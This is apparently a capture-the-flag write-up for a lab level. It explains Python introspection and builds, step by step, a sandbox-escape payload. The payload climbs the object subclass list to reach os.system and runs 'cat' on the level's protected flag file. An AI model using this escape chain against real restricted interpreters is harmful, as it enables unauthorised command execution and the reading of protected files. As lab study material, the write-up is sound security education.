# Snowcrash — Level07

## Python introspection

In a restricted Python environment, access to certain built-in functions and modules may be restricted.

However, Python's introspection mechanisms allow objects to expose information about their classes and inheritance hierarchy.

Introspection is Python's ability to inspect objects and classes at runtime.

### Special attributes

- `__class__`: returns the class of an object. For example, `().__class__` returns `tuple`.
- `__base__`: returns the primary base class of a class. For example, `tuple.__base__` returns `object`.
- `__subclasses__()`: returns the currently existing direct subclasses of a class.

## Step 1

The expression:

```python
().__class__.__base__.__subclasses__()
```

uses **Python introspection** to navigate Python's object hierarchy and retrieve the currently existing direct subclasses of the `object` class.

### Summary

| Expression | Result |
| --- | --- |
| `()` | Empty tuple |
| `().__class__` | `tuple` class |
| `().__class__.__base__` | `object` class |
| `().__class__.__base__.__subclasses__()` | List of direct subclasses of `object` |


### Findings

Among the available subclasses, `warnings.catch_warnings` is particularly interesting because it is a class implemented in Python rather than C.

Its `__init__` method is a Python function, and Python functions expose a special attribute called `__globals__`, which contains the global namespace of the module in which they were defined.

This namespace may contain references to previously imported modules, built-in functions, and other global objects.

From a security perspective, this demonstrates that restricting direct access to certain modules or functions does not necessarily prevent indirect access to Python's internal resources through introspection.

## Step 2

`list(map(lambda x: x.__name__, ().__class__.__base__.__subclasses__())).index('catch_warnings')`

1. `lambda x: x.__name__` creates an anonymous function that returns the name of its argument.
2. `map()` applies that function to every element of `classes`.
3. `list()` converts the resulting iterator into a list: `['int', 'str', 'tuple']`.
4. `.index('catch_warnings')` returns `165`

## Step 3

`().__class__.__base__.__subclasses__()[165].__init__.__globals__.keys()`

1. `__init__` - class initialisation method
2. `__globals__` - global names dictionary, which is available for `__init__` method
3. .keys() - shows the keys of the dictionary

### Findings

Among other keys we see 'sys', which gives us an idea to explore sys.modules, where Python stores references to loaded modules. 

## Step 4

`().__class__.__base__.__subclasses__()[165].__init__.__globals__['sys'].modules['os'].system('cat /home/flag07/.flag')`

1. ['sys'] — getting the sys module
2. .modules['os'] — retrieving the already loaded os module
3. .system('cat /home/flag07/.flag') — executing a system command

## Conclusion

Python sandbox escape through object introspection. The restricted interpreter exposes Python's class hierarchy, allowing access to sys.modules and os.system() despite disabled built-ins, resulting in command execution as flag07.

## References

- [Python Data Model](https://docs.python.org/3/reference/datamodel.html)
- [Python Special Attributes](https://docs.python.org/3/library/stdtypes.html#special-attributes)
- [Python Classes and Inheritance](https://docs.python.org/3/tutorial/classes.html#inheritance)


